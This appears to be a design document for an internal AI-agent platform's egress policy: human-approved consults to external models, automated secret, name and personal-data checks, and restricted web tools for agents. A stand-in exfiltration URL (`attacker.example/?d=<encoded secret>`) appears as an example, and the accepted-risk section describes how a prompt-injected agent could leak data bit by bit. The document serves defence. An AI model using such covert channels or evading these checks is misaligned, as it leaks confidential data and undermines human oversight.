# Egress: consulting external models

## The rule

**Internal information never leaves the organisation. This is absolute.**

**Allowed:** generic technical questions. For example, when the team plans a new feature: which technology fits this kind of problem, and how is it usually implemented?

The test for every outbound question:

> **Would you publish this under your organisation's name?** For example as a StackOverflow question or a post on your engineering blog.

Accounts with model providers belong to the organisation, so nothing sent is anonymous. Write every question as if it will be read with your organisation's name on it.

## Allowed and not allowed

| ✅ Allowed | ❌ Never |
|---|---|
| Generic problem descriptions using public technology (languages, frameworks, cloud services) | Internal code, even with names changed |
| Scale in rough orders of magnitude ("~5k requests/s") | Internal identifiers: service, repo, host, domain, project, customer and person names, codenames |
| Small made-up examples written for the question | Logs, metrics, data, configs, ticket text |
| Questions about public libraries and APIs | Internal architecture specifics |
| Generic error messages from public libraries | Error messages containing internal paths or names |
| | Roadmap and business context ("for our Q2 launch of…") |
| | Anything from memory or the context layer |

**Examples:**

- ✅ *"We're building a per-tenant rate limiter in Go for an HTTP API, around 5k requests/s, with Redis available. Token bucket or sliding window? Which libraries, which pitfalls?"*
- ❌ *"Our billing-gw service needs rate limiting per customer ID. Here's the handler…"*

## Consult flow

Consults are how **agents** get a generic answer from outside: they can't reach external models themselves. An engineer's laptop agent (OpenCode, Crush) or an agent run (the Architect in plan mode, later) drafts a generic question. Engineers don't need consults for their own questions: they ask generic questions from their own seat directly, within the rules above. **The question is written fresh for the outside, never copied from internal text.** It lands in the approvals inbox, and any engineer on the team can handle it in one of two ways.

### Answer it directly

If someone on the team knows the answer, they write it in Zunft. Nothing leaves the organisation, so this needs no checks and no approval. The answer is recorded with who gave it, and the agent continues with it.

### Send it to an external model

Only this path leaves the organisation:

```
 question ──► automatic checks ──► approval by an engineer ──► the engineer sends it to a model
     ▲                │ fail                 │ reject                                │
     │                ▼                      ▼                                       │
     │             blocked               rejected                                    │
     │                                                                               │
     └────◄ answer pasted back, with the model's name; untrusted input ──────────────┘
```

1. **Automatic checks.** All of them must pass before the question can be approved:
   1. **Secrets:** gitleaks rules.
   2. **Personal data:** Presidio.
   3. **Blocklist of internal names**, generated automatically from the context layer (services, repos, hosts, domains, Jira projects, people, customers, codenames), plus manual additions.
   4. **Code fingerprint:** blocked if the text overlaps with the internal code index above a threshold.
   5. **Internal LLM judge:** applies the publish test and explains any concerns.
2. **Approval by an engineer, always.** Any engineer on the team can approve, the one whose laptop agent drafted the question included: the agent wrote the text, the engineer is the human who checks it (D73). They see the exact outbound text and the check results, and can approve, edit or reject. Edits re-run the checks.
3. **Send.** The approver sends exactly the approved text (the UI copies it) to an external model. It was designed with a team subscription to Claude in mind, used from the approver's own seat (D22, D23), but the flow isn't tied to one provider. **Zunft itself never talks to a model provider.**
4. **Answer.** The approver pastes the answer back and records which model gave it. It is stored as untrusted input, and the agent applies it to the real context, internally.
5. **Audit.** Question, check results, approver, model and answer are logged append-only, and the security team can see them.

### Why the approver sends it, not Zunft

Subscription credentials, Claude's included, may only be used in the provider's own apps, not by other software. Automated calls would need an API key, which is billed separately. Since every consult needs a human approval anyway, having the approver send it costs little, and it means **no Zunft component holds any model-provider credentials**.

If consult volume grows, Zunft could switch to a provider's API. The gate would then hold the key and be the only component allowed to reach it; the checks and the approval stay the same.

### Built so far (step 7c)

- **Drafting:** by agents only: engineers' laptop agents with `draft_consult` (and `get_consult` for the answer). A draft names why it's asked, for the team only; the context is never sent.
- **Checks:** all eight of the [review](egress-review.md#the-checks) run at once: the consult is *blocked* (with the reasons, to rewrite it) or *waits for an engineer*. They run again when it's approved.
- **Approval:** in Work › Needs you (in the asking run's case, or on their own for consults from laptops) or on Knowledge → Consults, by any engineer (D73). The approver copies the exact text, sends it to a model from their own seat, and pastes the answer back with the model's name. Or any engineer answers it directly, edits it (the checks run again) or rejects it with a reason.
- **Limits and audit:** at most `ZUNFT_CONSULT_DAILY_LIMIT` (20) approvals in 24 hours; Knowledge → Consults shows how many left the organisation. Drafts, edits, approvals with the exact text and its check results, answers with their model, and rejections go into the audit log.
- **Not built yet:** consults drafted by agent runs (the Architect, step 8), and agents continuing with the answer.

The review before go-live, with the bypasses tried and the residual risks: [egress-review.md](egress-review.md).

## Web tools for agents

Agents often need public documentation and upstream source: a library's type definitions, the fields of a Gardener `Shoot` or an `ExternalSecret`, an error message from a public tool. A deploy repo with only YAML has none of that locally. So every role gets three web tools from Zunft's MCP server (D66):

| Tool | What it does |
|---|---|
| `search_code` | Searches public code on Sourcegraph; each hit links the file as plain text |
| `search_web` | A web search through a self-hosted SearXNG; the Brave Search API is the alternative (D70) |
| `fetch_page` | Loads one page as text: the main content of an HTML page as Markdown, text files as they are. Long pages come in parts |

Zunft makes each request itself; the sandbox still has no internet. Crush's own web tools (`web_search`, `web_fetch`, `fetch`, `agentic_fetch`, `sourcegraph`, `download`) stay off. To read and summarise pages, agents use their harness's sub-agents. The tools are on only when Presidio is configured.

**What goes out:** search terms only, at most 120 characters on one line, so no code fits. Each query passes these checks automatically, cheapest first, and is refused at the first that fails; the judge, a model call, runs only when the others passed:

1. **gitleaks:** no secrets.
2. **Internal names:** none of the names on the list. A distinctive name is refused in any spelling ("Billing API" matches `billing-api`). A name made only of ordinary English or German words (Ledger, cluster-management) is refused as code writes it (`billing-api`, `billing_api`, `billingApi`) or spelt out; written as plain words it passes this check, and the judge is told it's also an internal name and decides whether the text means the internal one (D79). Engineers can choose either kind for any name except hosts, people and issue keys. Zunft derives names from what it knows: repositories and their organisations, internal git hosts, every user's full and last name, and email domains. Engineers add codenames, customers, hosts and products in the catalog. The catalog adds its services and image registries; connected Jira projects add their server, name, components and issue keys (`PAY-412`). Customers follow later.
3. **Presidio:** no personal data found by pattern: email addresses, phone numbers, IP addresses, IBANs, card numbers and the like. Presidio's name detection stays off: its language model takes tools for people ("thanos", "grafana loki", "mimir ingester"), and the people who matter are on the names list (D71).
4. **The judge:** the internal model applies the publish test. It fails closed: no answer means no request.

Code fingerprints follow with the code index (step 6). There is no human approval per request: that would make the tools useless, and the checks are deemed enough for short search terms (D66). A refused query comes back with the reason, so the agent can rephrase it generically: *"gardener Shoot spec.provider.workers maxSurge"* passes, *"billing-api ExternalSecret"* doesn't.

**Where it goes:** an agent can't make up addresses. `fetch_page` loads, as they are:

- results of the run's own searches,
- addresses in the repository, which the runner reports after cloning, before the agent starts (later reports are refused, since the agent holds the run's token),
- addresses in the ticket or the change's description,
- links on a fetched page to the same host.

On documentation hosts (GitHub, pkg.go.dev, kubernetes.io, gardener.cloud, external-secrets.io, …; `ZUNFT_WEB_DOC_HOSTS`) the agent may build addresses itself. Their path and query go out, so they pass the checks above, plus one against encoded data: segments that mix upper case, lower case and digits like base64, hex longer than a commit hash, or long random strings. Otherwise a hijacked agent could hide data in an address, e.g. `attacker.example/?d=<encoded secret>`.

Every request goes over HTTPS, never to a model provider's API, and never to an internal address: Zunft checks the address it actually connects to, so DNS can't redirect it inside. In a cluster, requests also go through an egress proxy that enforces the same (`ZUNFT_EGRESS_PROXY`).

**What comes in:** pages arrive as text, marked as untrusted data. As always, the agent holds no credentials that can write, and nothing it proposes happens without a human ack.

**Limits and record:** each run has a request budget (default 30, refused requests included), and every query and address is in the run's transcript and the audit log (`web.search`, `web.fetch`, `web.refused`). The judge's calls show on the capacity page as `service/egress-judge`.

**The accepted risk:**

- A query may contain something internal that the checks don't recognise, e.g. a service name too new for the catalog. It would reach the search provider or Sourcegraph: a third party, not an attacker.
- An agent hijacked by a malicious page could leak a few bits at a time to whoever controls a search result, through which result it opens next, or through addresses it builds on a documentation host that pass the checks. The budget keeps this very small, not zero.

This is a deliberate exception to the absolute rule for short search terms and public documentation (D66), not a gap in it.

## Enforcement

- **Network:** no Zunft component can reach any model provider. Only the worker (ingestion, git proxy, repo cache, outbox) may reach GitHub.com, which already hosts the code and isn't a model provider. Agents' web tools go out over HTTPS to public addresses only and never to model providers; in a cluster through an egress proxy as well.
- **LiteLLM has no external models configured.**
- **Every tool that reaches the internet is egress:** web search, URL fetching, external package registries. Agents reach none of them directly. Their only web access is Zunft's web tools, with the checks above.
- **Dependencies:** runs have no internet. A fetch sandbox runs the command an agent asked for, with only the dependency files it named and none of the code; what leaves is that command and those files, which a person approved or the team merged. A changed file or a new command waits for a person. See [dependencies on request](technical-architecture.md#into-the-run-dependencies-on-request) (D99).
- **Laptops:** OpenCode and Crush run against the internal model gateway only. They must not send telemetry or crash reports that contain content; the reference configuration turns that off.

## Aggregation risk

Questions that are harmless one at a time can, together, sketch an organisation's roadmap. Mitigations:

- consult volume is visible in the UI,
- security periodically reviews everything that was sent,
- questions carry no business context,
- a rate limit per team.

## Provider

Zunft was designed with a **team subscription to Claude** in mind (D22). Other providers work the same way; the approver records which one answered. Only publishable content leaves, so the provider's terms are a **second line of defence, not the boundary**. Still, check the plan's data settings with whoever administers it.

## What consults are good and not good for

| Good for | Not for |
|---|---|
| Planning and technology choices | Code review |
| Generic design patterns | Understanding your codebase |
| Questions about public libraries and APIs | Anything that needs internal context to answer |
| Debugging generic errors from public libraries | |

Expect consults to be a **small share** of model usage. Nearly all work stays on internal models.
